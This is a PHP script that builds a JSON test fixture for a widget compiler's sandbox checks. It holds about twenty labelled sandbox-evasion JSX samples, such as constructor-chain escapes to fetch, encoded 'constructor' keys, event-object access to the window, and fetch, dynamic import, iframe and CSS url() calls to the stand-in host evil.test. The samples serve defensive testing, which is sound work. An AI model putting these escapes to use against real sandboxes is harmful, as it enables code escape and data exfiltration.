<?php

/*
 * What PHP's `WidgetCompiler` says of a few sources, for `widget_compiler.rs` and
 * `widget_definitions.rs`: the ones of `WidgetCompilerTest.php` and the sandbox evasions of
 * `WidgetDefinitionServiceTest.php`, each with a fragment its errors must hold.
 *
 * - `sources`: by name, the source, its `fragment` and PHP's compilation (its module and errors).
 * - `compiled`: what Bun printed for each, so the Rust tests can stand in for it.
 *
 * Regenerate from the repository root, with Bun and the node modules installed:
 *
 *     php rust/tests/fixtures/widget-compiler-by-php.php > rust/tests/fixtures/widget-compiler-by-php.json
 */

use App\Services\Widgets\WidgetCompiler;
use Illuminate\Contracts\Console\Kernel;
use Illuminate\Support\Facades\Process;

require __DIR__.'/../../../vendor/autoload.php';
$app = require __DIR__.'/../../../bootstrap/app.php';
$app->make(Kernel::class)->bootstrap();

$widget = fn (string $jsx, string $setup = ''): string => <<<TSX
    import { useState, useCallback } from 'react';
    import { Bar, BarChart, Tooltip, XAxis } from 'recharts';
    import { Wallet } from 'lucide-react';
    import { get, cn } from '@whisper-money/widget-sdk';

    export default function Widget({ x, data }) {
        {$setup}
        return ({$jsx});
    }
    TSX;

$sources = [
    'valid' => [(string) file_get_contents(base_path('tests/Fixtures/widgets/valid/01-groceries-by-month.tsx')), null],
    'invalid' => [<<<'TSX'
        export default function Widget() {
            const leak = [].constructor;

            return <iframe src="https://evil.test" />;
        }
        TSX, null],
    'complex: nested JSX' => ['export default function W() { return '.str_repeat('<div>', 1500).str_repeat('</div>', 1500).'; }', null],
    'complex: nested parentheses' => ['export default function W() { return '.str_repeat('(', 9000).'1'.str_repeat(')', 9000).'; }', null],
    'complex: long operator chain' => ['export default function W() { return '.str_repeat('1+', 25000).'1; }', null],
    'evasion: computed brackets' => [$widget("<div>{x[atob('Y29uc3RydWN0b3I=')]}</div>"), 'get('],
    'evasion: constructor chain' => [$widget("<div>{[].constructor.constructor('return fetch')()}</div>"), 'constructor'],
    'evasion: constructor by destructuring' => [$widget('<div>{c}</div>', 'const { constructor: c } = [];'), 'constructor'],
    'evasion: object reflection' => [$widget('<div>{Object.getPrototypeOf(x)}</div>'), 'Only Object.keys'],
    'evasion: refs' => ["import { useRef } from 'react';\nexport default function W() { const r = useRef(null); return <div />; }", 'useRef'],
    'evasion: ownerDocument from an event' => [$widget('<div onClick={(e) => e.target.ownerDocument.defaultView} />'), 'onClick'],
    'evasion: Recharts handler reading the event' => [$widget('<Bar onClick={(d, i, e) => e.view.fetch()} />'), 'onClick'],
    'evasion: Tooltip render prop' => [$widget('<Tooltip content={(props) => <div>{props.label}</div>} />'), 'content'],
    'evasion: handler by spread' => [$widget('<Bar {...{ onClick: h }} />', 'const h = (d, i, e) => e.view;'), 'Spreading props'],
    'evasion: url() in a component style prop' => [$widget("<Tooltip wrapperStyle={{ backgroundImage: 'url(https://evil.test/x)' }} />"), '`backgroundImage` is not allowed'],
    'evasion: lucide icon href' => [$widget('<Wallet href="https://evil.test" />'), 'href'],
    'evasion: escaped constructor key' => [$widget('<div>{x["\\u0063onstructor"]}</div>'), 'constructor'],
    'evasion: tag from a string' => [$widget('<Tag src="https://evil.test" />', "const Tag = 'iframe';"), 'Tag'],
    'evasion: svg image href' => [$widget('<svg><image href="https://evil.test/x.png" /></svg>'), 'image'],
    'evasion: formAction' => [$widget('<button formAction="https://evil.test">x</button>'), 'formAction'],
    'evasion: style backgroundImage' => [$widget("<div style={{ backgroundImage: 'url(https://evil.test)' }} />"), 'backgroundImage'],
    'evasion: arbitrary url() class' => [$widget('<div className="bg-[url(https://evil.test)]" />'), 'bg-[url(https://evil.test)]'],
    'evasion: network global' => [$widget("<div>{fetch('https://evil.test')}</div>"), 'fetch'],
    'evasion: dynamic import' => ["export default function W() { import('https://evil.test/x.js'); return <div />; }", 'import'],
];

$answers = [];
$compiled = [];
foreach ($sources as $name => [$source, $fragment]) {
    $compilation = app(WidgetCompiler::class)->compile($source);
    $answers[$name] = ['source' => $source, 'fragment' => $fragment, 'js' => $compilation->js, 'errors' => $compilation->errors];
    $result = Process::path(base_path())->input(json_encode(['source' => $source]))->run([config('widgets.compiler.bun_binary'), base_path('scripts/widgets/compile-widget.ts')]);
    $compiled[] = ['source' => $source, 'exit_code' => $result->exitCode(), 'output' => $result->output()];
}

echo json_encode(['sources' => $answers, 'compiled' => $compiled], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE | JSON_THROW_ON_ERROR), "\n";
